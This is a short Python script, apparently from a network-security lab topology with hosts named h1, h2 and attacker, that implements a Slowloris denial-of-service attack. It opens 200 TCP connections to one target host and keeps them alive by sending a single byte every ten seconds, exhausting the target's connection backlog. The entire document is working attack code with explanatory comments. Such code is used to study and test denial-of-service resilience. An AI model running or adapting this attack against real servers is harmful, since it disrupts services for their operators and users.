import socket, time

# Save all MACs from the topology
# This is assuming the attacker knows the MAC addresses of the targets
h1_MAC = "96:b7:ff:09:ad:8b"
h2_MAC = "1e:6e:91:bd:29:c6"
attacker_MAC = "e2:cd:d7:26:d9:10"

# All IPs on the topology:
h1_IP = "10.0.0.2"
h2_IP = "10.0.0.3"
attacker_IP = "10.0.0.1"

port = 9999
sockets = []

print("Starting Slowloris. Do CTRL+C to stop.")
# Try to create 200 connections to h2:
for i in range(200):
	# make a lot of connections:
	s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
	s.connect((h2_IP, port))
	sockets.append(s)
	
# this isn't even really necessary. h2's backlog fills up just from waiting for a recv call from 
# the open connections, but on a more secure system, this may be necessary:
while True:
	# send a bit of a data packet for each socket
	for s in sockets:
		s.send(b"X")
	# then wait 10 seconds before you continue
	time.sleep(10)
